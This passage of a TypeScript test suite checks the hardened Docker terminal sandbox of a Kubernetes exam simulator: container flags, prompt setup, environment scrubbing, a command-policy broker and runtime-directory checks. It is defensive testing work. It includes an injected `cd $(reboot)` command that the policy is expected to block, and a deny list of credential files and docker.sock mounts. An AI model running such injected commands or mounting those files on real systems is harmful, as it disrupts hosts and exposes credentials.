  return text.replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g, '').replace(/\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)/g, '');
}

test('SBXPROMPT-01 & SBXPROMPT-02: buildSandboxDockerRunArgs sets constant --hostname cka-sandbox, exact 7-key env, and strictly 4 mounts (zero /etc/passwd)', () => {
  const runArgs = buildSandboxDockerRunArgs({
    sessionId: 'sess-prompt-01',
    clusterName: 'cka-prompt01',
    image: 'kindest/node:v1.35.1',
    networkName: 'cka-sbx-net-sessprompt01',
    sandboxKubeconfigPath: '/tmp/sbx/kubeconfig',
    rcFilePath: '/tmp/sbx/bashrc',
    denyShimDir: '/tmp/sbx/bin',
    hostBrokerSocket: '/tmp/sbx/broker/broker.sock',
    uid: 1001,
    gid: 1001,
  });

  // Constant hardcoded --hostname cka-sandbox
  const hostnameIdx = runArgs.indexOf('--hostname');
  assert.ok(hostnameIdx >= 0, 'docker run args must include --hostname');
  assert.equal(runArgs[hostnameIdx + 1], 'cka-sandbox');
  assert.equal(SANDBOX_CONTAINER_HOSTNAME, 'cka-sandbox');

  // Hardened non-root read-only container flags intact
  assert.ok(runArgs.includes('--read-only'));
  assert.ok(runArgs.includes('--cap-drop=ALL'));
  assert.ok(runArgs.includes('--security-opt=no-new-privileges'));
  assert.ok(runArgs.includes('--pull=never'));
  assert.ok(runArgs.includes('--pids-limit=64'));
  assert.ok(runArgs.includes('--memory=192m'));
  assert.ok(runArgs.includes('--memory-swap=192m'));
  assert.ok(runArgs.includes('--cpus=0.5'));
  const userIdx = runArgs.indexOf('--user');
  assert.ok(userIdx >= 0);
  assert.equal(runArgs[userIdx + 1], '1001:1001');
  assert.ok(runArgs.includes('/tmp:rw,noexec,nosuid,nodev,size=64m,mode=1777'));
  assert.ok(runArgs.includes('/workspace:rw,noexec,nosuid,nodev,size=64m,uid=1001,gid=1001,mode=0700'));

  // Exact 7-key -e env allowlist preserved (no USER/LOGNAME/PS1 added to spawn env)
  const envKeys: string[] = [];
  for (let i = 0; i < runArgs.length; i += 1) {
    if (runArgs[i] === '-e' && typeof runArgs[i + 1] === 'string') {
      envKeys.push(runArgs[i + 1]!.split('=', 1)[0]!);
    }
  }
  assert.deepEqual(
    envKeys.sort(),
    ['CKA_CLUSTER', 'ETCDCTL_API', 'HOME', 'KUBECONFIG', 'LANG', 'PATH', 'TERM'],
  );

  // Strictly 4 `--mount type=bind` mounts ONLY (zero `-v`, zero /etc/passwd, /etc/shadow, /etc/sudoers, or docker.sock)
  assert.equal(runArgs.includes('-v'), false, 'SBXSTAGE-03: must use --mount instead of legacy -v');
  const mounts: string[] = [];
  for (let i = 0; i < runArgs.length; i += 1) {
    if (runArgs[i] === '--mount' && typeof runArgs[i + 1] === 'string') {
      mounts.push(runArgs[i + 1]!);
    }
  }
  assert.deepEqual(mounts, [
    `type=bind,source=/tmp/sbx/kubeconfig,target=${SANDBOX_CONTAINER_KUBECONFIG},readonly`,
    `type=bind,source=/tmp/sbx/bashrc,target=${SANDBOX_CONTAINER_BASHRC},readonly`,
    `type=bind,source=/tmp/sbx/bin,target=${SANDBOX_CONTAINER_BIN_DIR},readonly`,
    `type=bind,source=/tmp/sbx/broker/broker.sock,target=${SANDBOX_CONTAINER_BROKER_SOCKET}`,
  ]);
  for (const forbidden of ['/etc/passwd', '/etc/shadow', '/etc/sudoers', 'docker.sock']) {
    assert.equal(
      runArgs.some((a) => a.includes(forbidden)),
      false,
      `docker run args must never mount or reference ${forbidden}`,
    );
  }
});

test('SBXPROMPT-02 & SBXPROMPT-03: static single-quoted PS1 with balanced readline brackets, ordering before DEBUG trap, distinct node prompt, and zero process.env.USER leak', () => {
  const savedUser = process.env.USER;
  const savedLogname = process.env.LOGNAME;
  const workDir = mkdtempSync(join(tmpdir(), 'cka-prompt-static-'));
  try {
    process.env.USER = 'attacker';
    process.env.LOGNAME = 'attacker';

    const rc = examShellBootstrap({
      clusterName: 'cka-prompt02',
      kubeconfig: SANDBOX_CONTAINER_KUBECONFIG,
      rcFilePath: SANDBOX_CONTAINER_BASHRC,
      sandboxBroker: {
        socketPath: SANDBOX_CONTAINER_BROKER_SOCKET,
        token: 'tok-static-test',
        denyShimDir: SANDBOX_CONTAINER_BIN_DIR,
        context: 'workstation',
      },
    });

    // Single-quoted static PS1 literal, unset PROMPT_COMMAND, hardcoded learner USER/LOGNAME
    assert.match(rc, /^unset PROMPT_COMMAND$/m);
    assert.match(rc, /^export USER='learner'$/m);
    assert.match(rc, /^export LOGNAME='learner'$/m);
    assert.match(rc, /^export PS2='> '$/m);
    const ps1Match = rc.match(/^export PS1='([^']*)'$/m);
    assert.ok(ps1Match, 'PS1 must be exported as a single-quoted static literal');
    const ps1 = ps1Match[1]!;
    assert.equal(ps1, SANDBOX_LEARNER_PS1);
    assert.ok(ps1.includes(`${SANDBOX_LEARNER_USER}@${SANDBOX_LEARNER_HOSTNAME}`));
    assert.ok(ps1.includes('\\w'));
    assert.ok(ps1.includes('\\$'));

    // Zero \u (getpwuid), \h (hostname lookup), backticks, or $(...) command substitutions in PS1
    assert.equal(ps1.includes('\\u'), false, 'PS1 must not use \\u');
    assert.equal(ps1.includes('\\h'), false, 'PS1 must not use \\h');
    assert.equal(ps1.includes('$('), false, 'PS1 must not contain $(...) command substitutions');
    assert.equal(ps1.includes('`'), false, 'PS1 must not contain backticks');

    // Every ANSI escape sequence inside PS1 must be wrapped in balanced \[...\] readline brackets
    const openBrackets = (ps1.match(/\\\[/g) ?? []).length;
    const closeBrackets = (ps1.match(/\\\]/g) ?? []).length;
    assert.ok(openBrackets > 0 && openBrackets === closeBrackets, 'Readline \\[...\\] brackets must be balanced');
    const withoutBracketed = ps1.replace(/\\\[[^\]]*\\\]/g, '');
    assert.equal(withoutBracketed.includes('\\033'), false, 'No unbracketed ANSI escape sequences allowed in PS1');
    assert.equal(withoutBracketed.includes('\x1b'), false, 'No raw unbracketed ESC allowed in PS1');
    assert.equal(withoutBracketed, 'learner@cka-sandbox:\\w\\$ ');

    // SBXPROMPT-03: PS1, PS2, USER, LOGNAME, unset PROMPT_COMMAND, and $HOME/.bashrc seeding
    // MUST appear BEFORE shopt -s extdebug and trap ... DEBUG!
    const extdebugIdx = rc.indexOf('shopt -s extdebug');
    const trapIdx = rc.indexOf("trap '__cka_policy_debug \"$BASH_COMMAND\"' DEBUG");
    assert.ok(extdebugIdx > 0 && trapIdx > extdebugIdx);
    for (const snippet of [
      'unset PROMPT_COMMAND',
      "export USER='learner'",
      "export LOGNAME='learner'",
      `export PS1='${SANDBOX_LEARNER_PS1}'`,
      "export PS2='> '",
      'HOME/.bashrc',
    ]) {
      const idx = rc.indexOf(snippet);
      assert.ok(idx > 0 && idx < extdebugIdx, `${snippet} must appear before shopt -s extdebug`);
      assert.ok(idx < trapIdx, `${snippet} must appear before DEBUG trap`);
    }

    // Never leaks host process.env.USER / LOGNAME
    assert.equal(rc.includes('attacker'), false, 'rcfile must never embed process.env.USER/LOGNAME');
    const scrubbed = buildSanitizedTerminalEnv({
      clusterName: 'cka-prompt02',
      kubeconfig: SANDBOX_CONTAINER_KUBECONFIG,
      home: '/workspace',
      denyShimDir: SANDBOX_CONTAINER_BIN_DIR,
    });
    assert.deepEqual(
      Object.keys(scrubbed).sort(),
      ['CKA_CLUSTER', 'ETCDCTL_API', 'HOME', 'KUBECONFIG', 'LANG', 'PATH', 'TERM'],
    );
    assert.equal(scrubbed.USER, undefined);
    assert.equal(scrubbed.LOGNAME, undefined);

    const prepShell = prepareTerminalShell({
      clusterName: 'cka-prompt02',
      kubeconfig: join(workDir, 'k.conf'),
      workDir,
    });
    assert.deepEqual(
      Object.keys(prepShell.env).sort(),
      ['CKA_CLUSTER', 'ETCDCTL_API', 'HOME', 'KUBECONFIG', 'LANG', 'PATH', 'TERM'],
    );
    assert.equal(prepShell.env.USER, undefined);
    assert.equal(prepShell.env.LOGNAME, undefined);
    const prepRc = readFileSync(prepShell.args[1]!, 'utf8');
    assert.equal(prepRc.includes('attacker'), false);
    assert.ok(prepRc.includes(`export PS1='${SANDBOX_LEARNER_PS1}'`));

    // SBXPROMPT-02: ssh <node> policy bashrc must NOT use learner@cka-sandbox
    const nodeBashrc = buildNodePolicyBashrc();
    assert.equal(nodeBashrc.includes('learner@cka-sandbox'), false, 'buildNodePolicyBashrc must keep distinct node prompt');
    const nodeContextRc = examShellBootstrap({
      clusterName: 'cka-prompt02',
      kubeconfig: '/etc/kubernetes/admin.conf',
      sandboxBroker: {
        socketPath: SANDBOX_CONTAINER_BROKER_SOCKET,
        token: 'tok-node',
        context: 'node',
      },
    });
    assert.equal(nodeContextRc.includes('learner@cka-sandbox'), false, 'node context must not use workstation learner prompt');
  } finally {
    if (savedUser === undefined) delete process.env.USER;
    else process.env.USER = savedUser;
    if (savedLogname === undefined) delete process.env.LOGNAME;
    else process.env.LOGNAME = savedLogname;
    rmSync(workDir, { recursive: true, force: true });
  }
});

test('SBXPROMPT-03 & live PTY: learner@cka-sandbox prompt, cd transitions with 0 strikes & 0 redraw broker calls, cd $(reboot) blocked, idempotent re-source & nested bash -i', { timeout: 45_000 }, async () => {
  const savedUser = process.env.USER;
  const savedLogname = process.env.LOGNAME;
  const dir = realpathSync(mkdtempSync(join(tmpdir(), 'cka-prompt-pty-')));
  const isolatedHome = join(dir, 'home');
  const denyShimDir = join(dir, 'bin');
  const rcPath = join(dir, 'bashrc');
  const socketPath = join(dir, 'broker.sock');
  const token = randomBytes(32).toString('hex');

  mkdirSync(isolatedHome, { recursive: true, mode: 0o700 });
  writeDenyShims(denyShimDir, socketPath, token);

  const policyCheckCalls: string[] = [];
  const policyEvents: Array<{ cmd: string; action: string; code: string }> = [];

  const spyServer = createHttpServer((req, res) => {
    if (req.headers['x-cka-broker-token'] !== token) {
      res.statusCode = 403;
      res.end('FORBIDDEN');
      return;
    }
    const chunks: Buffer[] = [];
    req.on('data', (c: Buffer) => chunks.push(c));
    req.on('end', () => {
      const cmd = Buffer.concat(chunks).toString('utf8');
      if (req.url === '/policy-check') {
        policyCheckCalls.push(cmd);
        const decision = classifyTerminalCommand(cmd, { context: 'workstation' });
        if (decision.action === 'blocked') {
          policyEvents.push({ cmd, action: decision.action, code: decision.code });
          res.statusCode = 403;
          res.end(`BLOCK:${decision.code}`);
          return;
        }
        if (decision.action === 'warning') {
          policyEvents.push({ cmd, action: decision.action, code: decision.code });
        }
        res.statusCode = 200;
        res.end('ALLOW');
        return;
      }
      res.statusCode = 404;
      res.end('NOT_FOUND');
    });
  });

  await new Promise<void>((resolveListen, rejectListen) => {
    spyServer.once('error', rejectListen);
    spyServer.listen(socketPath, () => {
      spyServer.off('error', rejectListen);
      chmodSync(socketPath, 0o600);
      resolveListen();
    });
  });

  let pty: PtyProcessLike | null = null;
  try {
    process.env.USER = 'attacker';
    process.env.LOGNAME = 'attacker';

    const rcContent = examShellBootstrap({
      clusterName: 'cka-pty01',
      kubeconfig: join(dir, 'kubeconfig'),
      rcFilePath: rcPath,
      sandboxBroker: {
        socketPath,
        token,
        denyShimDir,
        context: 'workstation',
      },
    });
    writeFileSync(rcPath, `${rcContent}\n`, { encoding: 'utf8', mode: 0o600 });

    const env = buildSanitizedTerminalEnv({
      clusterName: 'cka-pty01',
      kubeconfig: join(dir, 'kubeconfig'),
      home: isolatedHome,
      denyShimDir,
    });

    pty = await createPty({
      shell: '/bin/bash',
      args: ['--rcfile', rcPath, '-i'],
      env,
      cwd: isolatedHome,
    });

    const chunks: string[] = [];
    let exited = false;
    pty.onData((chunk) => chunks.push(chunk));
    pty.onExit(() => {
      exited = true;
    });

    const cleanOutput = () => stripAnsiCodes(chunks.join(''));

    // 1. Fresh start renders `learner@cka-sandbox:~$ ` with 0 startup broker calls & 0 "I have no name!"
    await waitFor(() => cleanOutput().includes('learner@cka-sandbox:~$ '), 10_000);
    assert.equal(cleanOutput().includes('I have no name!'), false);
    assert.equal(cleanOutput().includes('attacker'), false);
    assert.equal(policyCheckCalls.length, 0, 'Shell startup must emit 0 broker /policy-check calls');
    assert.equal(policyEvents.length, 0, 'Shell startup must emit 0 policy events');

    // Verify seeded ~/.bashrc exists on isolated HOME
    assert.ok(existsSync(join(isolatedHome, '.bashrc')), 'Bootstrap must seed $HOME/.bashrc');

    // 2. Verify USER/LOGNAME inside PTY are 'learner' (never 'attacker')
    pty.write('printf "WHO_%s:%s:%s\\n" "ID" "$USER" "$LOGNAME"\n');
    await waitFor(() => cleanOutput().includes('WHO_ID:learner:learner'), 8_000);
    assert.equal(cleanOutput().includes('attacker'), false);

    // 3. `cd /tmp` updates prompt to `learner@cka-sandbox:/tmp$ ` with 0 strikes & 0 redraw broker calls
    const callsBeforeCdTmp = policyCheckCalls.length;
    pty.write('cd /tmp\n');
    await waitFor(() => cleanOutput().includes('learner@cka-sandbox:/tmp$ '), 8_000);
    const cdTmpCalls = policyCheckCalls.slice(callsBeforeCdTmp);
    assert.deepEqual(
      cdTmpCalls,
      ['cd /tmp'],
      'cd /tmp must only check the cd command itself with 0 prompt-redraw broker calls',
    );
    assert.equal(policyEvents.length, 0, 'cd /tmp must record 0 policy strikes/warnings');

    // 4. `cd ~` returns prompt to `learner@cka-sandbox:~$ ` with 0 strikes & 0 redraw broker calls
    const callsBeforeCdHome = policyCheckCalls.length;
    const homePromptsBefore = cleanOutput().split('learner@cka-sandbox:~$ ').length - 1;
    pty.write('cd ~\n');
    await waitFor(() => cleanOutput().split('learner@cka-sandbox:~$ ').length - 1 > homePromptsBefore, 8_000);
    const cdHomeCalls = policyCheckCalls.slice(callsBeforeCdHome);
    assert.deepEqual(
      cdHomeCalls,
      ['cd ~'],
      'cd ~ must only check the cd command itself with 0 prompt-redraw broker calls',
    );
    assert.equal(policyEvents.length, 0, 'cd ~ must record 0 policy strikes/warnings');

    // 5. SBXPROMPT-03: `cd $(reboot)` is STILL inspected and blocked by DEBUG policy trap!
    pty.write('cd $(reboot)\n');
    await waitFor(() => cleanOutput().includes('cka-policy: command blocked (HOST_POWER_CONTROL).'), 8_000);
    assert.ok(
      policyEvents.some((ev) => ev.action === 'blocked' && ev.code === 'HOST_POWER_CONTROL'),
      'cd $(reboot) must be blocked as HOST_POWER_CONTROL',
    );

    // 6. Re-sourcing `. ~/.bashrc` in the same shell: 0 readonly errors, 0 duplicate PATH shims
    const strikesBeforeResrc = policyEvents.length;
    pty.write('. ~/.bashrc && printf "RESRC_%s=%s\\n" "PATH" "$PATH"\n');
    await waitFor(() => cleanOutput().includes('RESRC_PATH='), 8_000);
    const resrcMatch = cleanOutput().match(/RESRC_PATH=([^\r\n]+)/);
    assert.ok(resrcMatch, 'Expected RESRC_PATH output after re-sourcing ~/.bashrc');
    const resrcPathEntries = resrcMatch[1]!.split(':');
    assert.equal(resrcPathEntries[0], denyShimDir);
    assert.equal(
      resrcPathEntries.filter((p) => p === denyShimDir).length,
      1,
      'Re-sourcing ~/.bashrc must not duplicate denyShimDir in PATH',
    );
    assert.equal(cleanOutput().includes('readonly variable'), false, 'Re-sourcing ~/.bashrc must emit 0 readonly variable errors');
    assert.equal(policyEvents.length, strikesBeforeResrc, 'Re-sourcing ~/.bashrc must emit 0 extra policy events');

    // 7. Nested `bash -i` subshell renders `learner@cka-sandbox:~$ ` with 0 readonly errors,
    //    0 duplicate PATH shims, 0 "I have no name!", and keeps CKA aliases + readonly PATH active!
    const homePromptsBeforeSub = cleanOutput().split('learner@cka-sandbox:~$ ').length - 1;
    pty.write('bash -i\n');
    await waitFor(() => cleanOutput().split('learner@cka-sandbox:~$ ').length - 1 > homePromptsBeforeSub, 8_000);
    pty.write('printf "SUB_%s=%s|K=%s\\n" "PATH" "$PATH" "$(type -t k)"; exit\n');
    await waitFor(() => /SUB_PATH=[^\r\n]+\|K=function/.test(cleanOutput()), 8_000);
    const subMatch = cleanOutput().match(/SUB_PATH=([^|\r\n]+)\|K=function/);
    assert.ok(subMatch, 'Expected SUB_PATH output from nested bash -i');
    const subPathEntries = subMatch[1]!.split(':');
    assert.equal(subPathEntries[0], denyShimDir);
    assert.equal(
      subPathEntries.filter((p) => p === denyShimDir).length,
      1,
      'Nested bash -i must not duplicate denyShimDir in PATH',
    );

    pty.write('exit\n');
    await waitFor(() => exited, 8_000);
    pty.kill();

    const finalTranscript = cleanOutput();
    assert.equal(finalTranscript.includes('I have no name!'), false);
    assert.equal(finalTranscript.includes('readonly variable'), false);
    assert.equal(finalTranscript.includes('attacker'), false);
  } finally {
    pty?.kill();
    if (savedUser === undefined) delete process.env.USER;
    else process.env.USER = savedUser;
    if (savedLogname === undefined) delete process.env.LOGNAME;
    else process.env.LOGNAME = savedLogname;
    spyServer.closeAllConnections?.();
    await new Promise<void>((resolveClose) => spyServer.close(() => resolveClose()));
    rmSync(dir, { recursive: true, force: true });
  }
});

test('Docker kindest/node smoke check (unmapped UID 1001:1001): zero "I have no name!", hostname cka-sandbox, cd transitions, and nested bash -i', { timeout: 45_000 }, async (t) => {
  let kindestImage: string | undefined;
  try {
    const out = execFileSync('docker', ['images', '--format', '{{.Repository}}:{{.Tag}}'], {
      encoding: 'utf8',
      timeout: 5_000,
      stdio: ['ignore', 'pipe', 'ignore'],
    });
    kindestImage = out
      .split(/\r?\n/)
      .map((line) => line.trim())
      .find((line) => /^kindest\/node:[^\s<>]+$/.test(line) && !line.endsWith(':<none>'));
  } catch {
    kindestImage = undefined;
  }

  if (!kindestImage) {
    t.skip('Docker daemon or local kindest/node:* image unavailable on this host');
    return;
  }

  const dir = realpathSync(mkdtempSync(join(tmpdir(), 'cka-prompt-docker-')));
  const rcPath = join(dir, 'bashrc');
  const binDir = join(dir, 'bin');
  mkdirSync(binDir, { recursive: true, mode: 0o755 });
  chmodSync(dir, 0o755);

  const rcContent = examShellBootstrap({
    clusterName: 'cka-docker01',
    kubeconfig: SANDBOX_CONTAINER_KUBECONFIG,
    rcFilePath: SANDBOX_CONTAINER_BASHRC,
    sandboxBroker: {
      socketPath: SANDBOX_CONTAINER_BROKER_SOCKET,
      token: 'smoke-tok',
      denyShimDir: SANDBOX_CONTAINER_BIN_DIR,
      context: 'workstation',
    },
  });
  writeFileSync(rcPath, `${rcContent}\n`, { encoding: 'utf8', mode: 0o644 });
  chmodSync(rcPath, 0o644);

  const containerEnv = buildSanitizedTerminalEnv({
    clusterName: 'cka-docker01',
    kubeconfig: SANDBOX_CONTAINER_KUBECONFIG,
    home: '/workspace',
    denyShimDir: SANDBOX_CONTAINER_BIN_DIR,
  });

  const dockerArgs: string[] = [
    'run',
    '--rm',
    '--init',
    '-it',
    '--hostname',
    SANDBOX_CONTAINER_HOSTNAME,
    '--user',
    '1001:1001',
    '--cap-drop=ALL',
    '--security-opt=no-new-privileges',
    '--read-only',
    '--tmpfs',
    '/tmp:rw,noexec,nosuid,nodev,size=64m,mode=1777',
    '--tmpfs',
    '/workspace:rw,noexec,nosuid,nodev,size=64m,uid=1001,gid=1001,mode=0700',
    '-w',
    '/workspace',
    '--pids-limit=64',
    '--memory=192m',
    '--memory-swap=192m',
    '--cpus=0.5',
    '--network=none',
    '--pull=never',
    '--entrypoint',
    '/bin/bash',
  ];
  for (const [k, v] of Object.entries(containerEnv)) {
    dockerArgs.push('-e', `${k}=${v}`);
  }
  dockerArgs.push(
    '-v',
    `${rcPath}:${SANDBOX_CONTAINER_BASHRC}:ro`,
    '-v',
    `${binDir}:${SANDBOX_CONTAINER_BIN_DIR}:ro`,
    kindestImage,
    '--rcfile',
    SANDBOX_CONTAINER_BASHRC,
    '-i',
  );

  const pty = await createPty({
    shell: 'docker',
    args: dockerArgs,
    env: {
      PATH: process.env.PATH ?? '/usr/local/bin:/usr/bin:/bin',
      HOME: dir,
      TERM: 'xterm-256color',
      LANG: 'C.UTF-8',
      ...(process.env.DOCKER_HOST ? { DOCKER_HOST: process.env.DOCKER_HOST } : {}),
    },
    cwd: dir,
  });

  const chunks: string[] = [];
  let exited = false;
  pty.onData((chunk) => chunks.push(chunk));
  pty.onExit(() => {
    exited = true;
  });

  const cleanOutput = () => stripAnsiCodes(chunks.join(''));

  try {
    await waitFor(() => cleanOutput().includes('learner@cka-sandbox:~$ '), 15_000);
    assert.equal(cleanOutput().includes('I have no name!'), false);

    pty.write('printf "INFO_%s:%s:%s:%s:%s\\n" "OK" "$(id -u)" "$(hostname)" "$USER" "$LOGNAME"\n');
    await waitFor(() => cleanOutput().includes('INFO_OK:1001:cka-sandbox:learner:learner'), 10_000);

    pty.write('cd /tmp\n');
    await waitFor(() => cleanOutput().includes('learner@cka-sandbox:/tmp$ '), 8_000);

    const homePromptsBefore = cleanOutput().split('learner@cka-sandbox:~$ ').length - 1;
    pty.write('cd ~\n');
    await waitFor(() => cleanOutput().split('learner@cka-sandbox:~$ ').length - 1 > homePromptsBefore, 8_000);

    pty.write('. ~/.bashrc && printf "DKR_%s=%s\\n" "RESRC" "$PATH"\n');
    await waitFor(() => cleanOutput().includes('DKR_RESRC='), 8_000);
    const dkrResrc = cleanOutput().match(/DKR_RESRC=([^\r\n]+)/);
    assert.ok(dkrResrc);
    assert.equal(
      dkrResrc[1]!.split(':').filter((p) => p === SANDBOX_CONTAINER_BIN_DIR).length,
      1,
      'Re-sourcing ~/.bashrc inside kindest/node must not duplicate /etc/cka-sandbox/bin',
    );

    const promptsBeforeNested = cleanOutput().split('learner@cka-sandbox:~$ ').length - 1;
    pty.write('bash -i\n');
    await waitFor(() => cleanOutput().split('learner@cka-sandbox:~$ ').length - 1 > promptsBeforeNested, 8_000);
    pty.write('printf "DKR_%s=%s\\n" "SUB" "$PATH"; exit\n');
    await waitFor(() => cleanOutput().includes('DKR_SUB='), 8_000);
    const dkrSub = cleanOutput().match(/DKR_SUB=([^\r\n]+)/);
    assert.ok(dkrSub);
    assert.equal(
      dkrSub[1]!.split(':').filter((p) => p === SANDBOX_CONTAINER_BIN_DIR).length,
      1,
      'Nested bash -i inside kindest/node must not duplicate /etc/cka-sandbox/bin',
    );

    pty.write('exit\n');
    await waitFor(() => exited, 8_000);
    pty.kill();

    const transcript = cleanOutput();
    assert.equal(transcript.includes('I have no name!'), false, 'kindest/node under unmapped UID 1001:1001 must never print "I have no name!"');
    assert.equal(transcript.includes('readonly variable'), false, 'kindest/node re-source and nested bash -i must emit 0 readonly variable errors');
  } finally {
    pty.kill();
    rmSync(dir, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------
// 10. Item 247 (PM Item 245): P0 Prod WSS Terminal Sandbox Runtime Staging,
//     3-Layer Mount Integrity & `/workspace/<lab-id>` Lab Switching
// ---------------------------------------------------------------------------

test('SBXSTAGE-01: resolveSandboxRuntimeDir defaults to /run/cka-sandbox in mandatoryContainer, forbids /run/cka-simulator and /tmp/os.tmpdir, and enforces non-symlink uid-owned 0700 dir', () => {
  const validFixture = createTestSandboxRuntimeDir('sbxstage01-ok-');
  const badPermFixture = createTestSandboxRuntimeDir('sbxstage01-perm-');
  const symlinkHolder = createTestSandboxRuntimeDir('sbxstage01-sym-');
  const symlinkPath = join(symlinkHolder.dir, 'link-rt');
  symlinkSync(validFixture.dir, symlinkPath);
  const filePath = join(symlinkHolder.dir, 'not-a-dir');
  writeFileSync(filePath, 'x', { mode: 0o600 });

  try {
    // Valid owned 0700 non-tmp dir succeeds under mandatoryContainer
    const resolved = resolveSandboxRuntimeDir(
      { CKA_SANDBOX_RUNTIME_DIR: validFixture.dir },
      { mandatoryContainer: true },
    );
    assert.equal(resolved, realpathSync(validFixture.dir));

    // Default when unset under mandatoryContainer targets /run/cka-sandbox (fails closed when absent)
    assert.throws(
      () =>
        resolveSandboxRuntimeDir(
          {},
          {
            mandatoryContainer: true,
            lstatSyncFn: (p) => {
              assert.equal(p, DEFAULT_SANDBOX_RUNTIME_DIR);
              const err = new Error('ENOENT') as NodeJS.ErrnoException;
              err.code = 'ENOENT';
              throw err;
            },
          },
        ),
      /CKA_SANDBOX_RUNTIME_DIR \(\/run\/cka-sandbox\) is inaccessible/,
    );

    // Forbidden paths under mandatoryContainer: /run/cka-simulator (+ subpaths), /tmp, /var/tmp, /private/tmp, os.tmpdir()
    for (const forbidden of [
      '/run/cka-simulator',
      '/run/cka-simulator/sandbox',
      '/tmp',
      '/tmp/cka-sandbox',
      '/private/tmp',
      '/private/tmp/cka-sandbox',
      '/var/tmp',
      '/var/tmp/cka-sandbox',
      tmpdir(),
      join(tmpdir(), 'sub'),
      '',
      '   ',
      'relative/path',
      '/run/cka-sandbox/../cka-simulator',
      '/run/cka,sandbox',
    ]) {
      assert.throws(
        () =>
          resolveSandboxRuntimeDir(
            { CKA_SANDBOX_RUNTIME_DIR: forbidden },
            { mandatoryContainer: true },
          ),
        (err: unknown) => err instanceof SandboxUnavailableError,
        `mandatoryContainer must reject CKA_SANDBOX_RUNTIME_DIR=${JSON.stringify(forbidden)}`,
      );
    }

    // Reject symlink
    assert.throws(
      () =>
        resolveSandboxRuntimeDir(
          { CKA_SANDBOX_RUNTIME_DIR: symlinkPath },
          { mandatoryContainer: true },
        ),
      /must not be a symbolic link/,
    );

    // Reject regular file
    assert.throws(
      () =>
        resolveSandboxRuntimeDir(
          { CKA_SANDBOX_RUNTIME_DIR: filePath },
          { mandatoryContainer: true },
        ),
      /must be a directory/,
    );

    // Reject group/world permission bits (0755, 0777, 0710)
    for (const badMode of [0o755, 0o777, 0o710]) {
      chmodSync(badPermFixture.dir, badMode);
      assert.throws(
        () =>
          resolveSandboxRuntimeDir(
            { CKA_SANDBOX_RUNTIME_DIR: badPermFixture.dir },
            { mandatoryContainer: true },
          ),
        /must have mode 0700/,
      );
    }

    // Reject wrong UID
    if (typeof process.getuid === 'function') {
      const wrongUid = process.getuid() + 1;
      assert.throws(
        () =>
          resolveSandboxRuntimeDir(
            { CKA_SANDBOX_RUNTIME_DIR: validFixture.dir },
            { mandatoryContainer: true, getuidFn: () => wrongUid },
          ),
        /must be owned by uid/,
      );
    }

    // createMainServer() fails closed at startup on forbidden /tmp or /run/cka-simulator runtime dir
    for (const badStartupDir of ['/tmp', '/run/cka-simulator', '/run/cka-simulator/sandbox']) {
      assert.throws(
        () =>
          createMainServer({
            env: {
              ...buildBoundaryEnv('production'),
              CKA_SANDBOX_RUNTIME_DIR: badStartupDir,
            },
            webDistDir: null,
            logger: false,
          }),
        (err: unknown) => err instanceof SandboxUnavailableError,
        `createMainServer must fail closed at startup for CKA_SANDBOX_RUNTIME_DIR=${badStartupDir}`,
      );
    }

    // Local dev (!mandatoryContainer): Linux unset falls back to os.tmpdir(); explicit /run/cka-simulator still rejected
    assert.equal(
      resolveSandboxRuntimeDir({}, { mandatoryContainer: false, platform: 'linux' }),
      tmpdir(),
    );
    assert.throws(
      () =>
        resolveSandboxRuntimeDir(
          { CKA_SANDBOX_RUNTIME_DIR: '/run/cka-simulator' },
          { mandatoryContainer: false },
        ),
      /forbidden under \/run\/cka-simulator/,
    );
    assert.throws(
      () =>
        resolveSandboxRuntimeDir(
          { CKA_SANDBOX_RUNTIME_DIR: symlinkPath },
          { mandatoryContainer: false },
        ),
      /must not be a symbolic link/,
    );
  } finally {
    chmodSync(badPermFixture.dir, 0o700);
    validFixture.cleanup();
    badPermFixture.cleanup();
    symlinkHolder.cleanup();
  }
});

test('SBXSTAGE-02 & SBXSTAGE-03: assertStagedSandboxArtifacts, formatDockerBindMount, and SANDBOX_MOUNT_GUARD_SCRIPT fail closed on symlink/dir/mode/comma violations', async () => {
  const rt = createTestSandboxRuntimeDir('sbxstage02-');
  const artifactDir = mkdtempSync(join(rt.dir, 'cka-sbx-'));
  chmodSync(artifactDir, 0o700);
  const bashrcPath = join(artifactDir, 'bashrc');
  const kubeconfigPath = join(artifactDir, 'kubeconfig');
  const denyShimDir = join(artifactDir, 'bin');
  const brokerDir = join(artifactDir, 'broker');
  const brokerSocketPath = join(brokerDir, 'broker.sock');

  writeFileSync(bashrcPath, '# rc\n', { mode: 0o600 });
  chmodSync(bashrcPath, 0o600);
  writeFileSync(kubeconfigPath, 'apiVersion: v1\n', { mode: 0o600 });
  chmodSync(kubeconfigPath, 0o600);
  writeDenyShims(denyShimDir, SANDBOX_CONTAINER_BROKER_SOCKET, 'tok');
  mkdirSync(brokerDir, { recursive: true, mode: 0o700 });

  const brokerServer = createHttpServer((_req, res) => res.end('ok'));
  await new Promise<void>((resolveListen) => brokerServer.listen(brokerSocketPath, () => resolveListen()));
  chmodSync(brokerSocketPath, 0o600);

  const validPaths = {
    artifactDir,
    bashrcPath,
    kubeconfigPath,
    denyShimDir,
    brokerDir,
    brokerSocketPath,
  };

  try {
    // Happy path passes lstatSync verification
    assert.doesNotThrow(() => assertStagedSandboxArtifacts(validPaths));

    // Mode violation on bashrc (0644 instead of 0600)
    chmodSync(bashrcPath, 0o644);
    assert.throws(() => assertStagedSandboxArtifacts(validPaths), /bashrc must have mode 0600/);
    chmodSync(bashrcPath, 0o600);

    // Directory where bashrc file expected (exact Defect A regression guard)
    const dirWhereFile = join(artifactDir, 'bashrc-dir');
    mkdirSync(dirWhereFile, { mode: 0o700 });
    assert.throws(
      () => assertStagedSandboxArtifacts({ ...validPaths, bashrcPath: dirWhereFile }),
      /bashrc must be a non-symlink regular file/,
    );

    // Symlink where kubeconfig expected
    const kcLink = join(artifactDir, 'kc-link');
    symlinkSync(kubeconfigPath, kcLink);
    assert.throws(
      () => assertStagedSandboxArtifacts({ ...validPaths, kubeconfigPath: kcLink }),
      /kubeconfig must be a non-symlink regular file/,
    );

    // Directory where broker.sock expected
    assert.throws(
      () => assertStagedSandboxArtifacts({ ...validPaths, brokerSocketPath: brokerDir }),
      /broker\.sock must be a non-symlink Unix domain socket/,
    );

    // Writable deny-shim rejected
    const dockerShim = join(denyShimDir, 'docker');
    chmodSync(dockerShim, 0o755);
